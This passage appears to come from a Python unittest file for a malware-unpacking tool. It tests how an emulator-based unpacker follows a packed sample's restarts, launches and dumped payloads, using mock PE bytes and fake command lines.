        start, = Start.of_payloads([(f"written to {one}", "file-00.exe", b"MZ")], list(map(vars, launches)),
                                   [(two, b"MZ")])
        self.assertEqual([(way.program, way.command) for way in (start, *start.of(b"MZ unpacked").others)],
                         [(one, "a.exe 1"), (two, "a.exe 3"), (one, "a.exe 2")])

    def test_report_keeps_observed_launches_beyond_emulation_limit(self):
        ways = [Launch(PATH, f'"{PATH}" {n}', how="CreateProcessW", order=n) for n in range(7)]
        data = bytes(pe_fixture())
        start, = Start.of_payloads([(f"written to {PATH}", "file.exe", data)], list(map(vars, ways)))
        self.assertEqual(len(start.others), 3)
        self.assertEqual(start.recorded_launches, tuple(ways))

    def test_depth_limit_only_reaches_the_program_above_it(self):
        walker = LayerWalker(None, SimpleNamespace(max_output=1, time_limit=1, recursive=True), None)
        walker.layers = [dict(id=i, parent=parent, status=status, run=run, executable=True, format="pe", size=i,
                              path=str(i), sha256=str(i)) for i, (parent, status, run) in enumerate([
                                  (None, "payload-extracted", None), (0, "inspected", "started"),
                                  (0, "inspected", "released"), (2, "partial", "released")])]
        walker.layers[3]["depth_limit"] = True
        self.assertNotIn("depth_limit", walker.final_result())
        walker.layers[3]["parent"] = 1
        self.assertTrue(walker.final_result()["depth_limit"])

    def test_final_uncertainty_uses_the_layer_with_competing_launches(self):
        walker = LayerWalker(None, SimpleNamespace(max_output=1, time_limit=1, recursive=True), None)
        walker.layers = [dict(id=i, parent=parent, status="payload-extracted", run=run, executable=True, format="pe",
                              size=i, path=str(i), sha256=str(i)) for i, (parent, run) in enumerate([
                                  (None, None), (0, "started"), (1, "scheduled"), (0, "started")])]
        result = walker.final_result()
        self.assertEqual((result["layer"], result["uncertain"], result["uncertain_layer"], result["uncertain_run"]),
                         (2, True, 0, "started"))

    def test_a_started_dll_is_a_result_when_no_standalone_program_was_started(self):
        walker = LayerWalker(None, SimpleNamespace(max_output=1, time_limit=1, recursive=True), None)
        for mapped in (True, False):
            walker.layers = [dict(id=i, parent=None if i == 0 else 0, executable=True, format="pe", size=i, path=str(i),
                                  sha256=str(i), status="payload-extracted" if i == 0 else "inspected") for i in range(2)]
            walker.layers[1].update(dll=True, mapped_dll=mapped, run="started")
            result = walker.final_result()
            self.assertEqual((result["layer"], result["dll"]), (1, True))
            walker.layers.append(dict(walker.layers[0], id=2, parent=0, path="2", status="inspected", run="started"))
            result = walker.final_result()
            self.assertEqual(result["layer"], 2)
            self.assertNotIn("uncertain", result)

    def test_a_memory_prefix_donates_its_launch_only_to_a_unique_file(self):
        prefix = bytes(pe_fixture())
        launch = Start(prefix, Launch(PATH, f'"{PATH}" pass'))
        memory = Payload("carve.exe", "file in memory", prefix, "started", start=launch)
        complete = Payload("complete.exe", "decoded", prefix + b"overlay")
        twin = Payload("other.exe", "decoded", prefix + b"overlay plus extra data")
        parent = {"id": 0, "depth": 0, "name": "loader.exe"}
        for files in ((memory, complete), (memory, twin, complete)):
            with self.subTest(files=len(files)):
                walker = LayerWalker(None, SimpleNamespace(max_output=1, time_limit=1, recursive=True), None)
                with patch.object(walker, "visit", return_value={}) as visit:
                    walker.follow(files, parent)
                if len(files) == 2:
                    entry, = visit.call_args_list
                    self.assertEqual((entry.args[0], entry.kwargs["run"]), (complete.data, "started"))
                    self.assertEqual((entry.kwargs["start"].data, entry.kwargs["start"].command),
                                     (complete.data, launch.command))
                else:
                    self.assertEqual([call.args[0] for call in visit.call_args_list], [item.data for item in files])


class RestartTests(unittest.TestCase):
    """The emulator is replaced by a table: what each command line of the sample does."""

    def follow(self, table, ways=(), **launch):
        first = Start.first(b"MZ sample", "a.exe")

        def restart(name, **launch):
            return Start(first.data, Launch(first.program, f'"{first.program}" {name}'.strip(), **launch))

        first.others = tuple(restart(name, **launch) for name in ways)
        seen = []

        def run(data, pe, start, folder, timeout, sys32_dir):
            argument = start.command.partition('" ')[2]
            seen.append(argument)
            payload, following = table[argument]
            details = {"behavior": {"commands": [f"from {argument}"]}, "dumped_payloads": [],
                       "started_files": [], "starts": list(map(restart, following))}
            folder.mkdir(parents=True)
            (folder / "backend.log").write_text(f"log of {argument}\n")
            if payload is None:
                raise NothingUnpacked("nothing", details)
            (folder / "payload").write_bytes(payload)
            details["dumped_payloads"].append({"path": "payload", "kind": "pe", "origin": "in memory", "started": True,
                                               "sha256": sha256(payload).hexdigest()})
            return b"", None, None, [], details

        with tempfile.TemporaryDirectory() as folder, patch("unpack_unicorn.run_unicorn_unpack", run):
            pe = SimpleNamespace()
            try:
                details = unpack_child.follow_starts(pe, first, Path(folder), 60, None)[4]
            except NothingUnpacked as exc:
                details = exc.details
            left = sorted(path.name for path in Path(folder).iterdir())
            return seen, details, left, (Path(folder) / "backend.log").read_text()

    def test_restarts_are_followed_until_one_gives_a_program(self):
        seen, details, left, log = self.follow({"": (None, ["one", "two"]), "one": (None, []), "two": (b"MZ inner", ["three"])})
        self.assertEqual(seen, ["", "one", "two"])
        self.assertEqual([command.rpartition(" ")[2] for command in details["restarts"]], ["one", "two"])
        self.assertEqual(details["behavior"]["commands"], ["from ", "from one", "from two"])
        self.assertEqual(left, ["backend.log", "payload"])
        self.assertIn("log of two", log)

    def test_only_what_the_program_itself_started_is_called_a_restart(self):
        table = {"": (None, ["one"]), "one": (None, []), "other": (None, [])}
        for launch in {}, {"run": None}, {"run": "scheduled", "later": True}:
            seen, details, _, _ = self.follow(table, ["other"], **launch)
            self.assertEqual((seen, [command.rpartition(" ")[2] for command in details["restarts"]]), (["", "other", "one"], ["one"]))

    def test_a_restart_in_another_folder_counts_although_peelback_tried_that_command(self):
        first = Start.first(b"MZ", "a.exe")
        again = [Start(b"MZ", replace(first.launch, command="b.exe", cwd=cwd, run=run))
                 for cwd, run in (("C:\\one", None), ("C:\\two", "started"))]
        first.others = again[:1]
        run = [NothingUnpacked("nothing", {"starts": starts}) for starts in ([again[1]], [], [])]
        with tempfile.TemporaryDirectory() as folder, patch("unpack_unicorn.run_unicorn_unpack", side_effect=[*run, *run]):
            place = Path(folder)
            unpack_child.follow_starts(None, first, place, 60, None, unpack_child._checkpoint)
            records = [unpack_child._read_run(place / f"run{number}", b"MZ", "time") for number in (1, 2, 3)]
            run[0].details["starts"] = again[1:]  # The first pass took it.
            with self.assertRaises(NothingUnpacked) as caught:
                unpack_child.follow_starts(None, first, place, 60, None)
        self.assertEqual([record["restart"] for record in records], [False, False, True])
        self.assertEqual(caught.exception.details["restarts"], ["b.exe"])

    def test_a_sample_that_starts_itself_forever_ends(self):
        self.assertEqual(self.follow({"": (None, [""])})[0], [""])
        seen, details, _, _ = self.follow({"": (None, ["1"]), "1": (None, ["2"]), "2": (None, ["3"]), "3": (None, ["4"])})
        self.assertEqual(len(seen), unpack_child.MAX_RUNS)
        self.assertEqual(len(details["restarts"]), unpack_child.MAX_RUNS - 1)

    def test_a_program_that_ran_at_once_is_enough(self):
        seen, details, _, _ = self.follow({"": (b"MZ inner", ["again"])})
        self.assertEqual(seen, [""])
        self.assertNotIn("restarts", details)

    def test_a_failed_restart_preserves_the_first_payload_and_reports_the_error(self):
        seen, details, left, _ = self.follow({"": (b"MZ first", [])}, ["missing"])
        self.assertEqual(seen, ["", "missing"])
        self.assertEqual(details["emulator_error"], "KeyError: 'missing'")
        self.assertIn("payload", left)

    def test_a_run_with_reported_errors_still_contributes_to_the_result(self):
        details = {"emulator_error": "KeyError: 'whole'", "dumped_payloads": [], "starts": [Start.first(b"MZ", "b.exe")]}
        with tempfile.TemporaryDirectory() as folder, patch("unpack_unicorn.run_unicorn_unpack") as run:
            run.side_effect = [NothingUnpacked("nothing", details), (b"", b"MZ", None, [], {"dumped_payloads": []})]
            destination = Path(folder)
            (destination / "run2").mkdir()
            result = unpack_child.follow_starts(None, Start.first(b"MZ", "a.exe"), destination, 60, None)
            self.assertEqual(result[4]["emulator_error"], "KeyError: 'whole'")

    def test_argument_case_matters(self):
        seen, _, _, _ = self.follow({"": (None, ["first", "First"]), "first": (None, []), "First": (None, [])})
        self.assertEqual(seen, ["", "first", "First"])

    def test_each_way_in_which_another_program_starts_it_counts(self):
        seen, details, left, _ = self.follow({"": (b"MZ first", ["again"]), "/b": (None, []), "/c": (b"MZ second", [])}, ["/b", "/c"])
        self.assertEqual(seen, ["", "/b", "/c"])
        self.assertEqual([item["path"] for item in details["dumped_payloads"]], ["payload", "dumped/run3-payload"])
        self.assertEqual(left, ["backend.log", "dumped", "payload"])


if __name__ == "__main__":
    unittest.main()
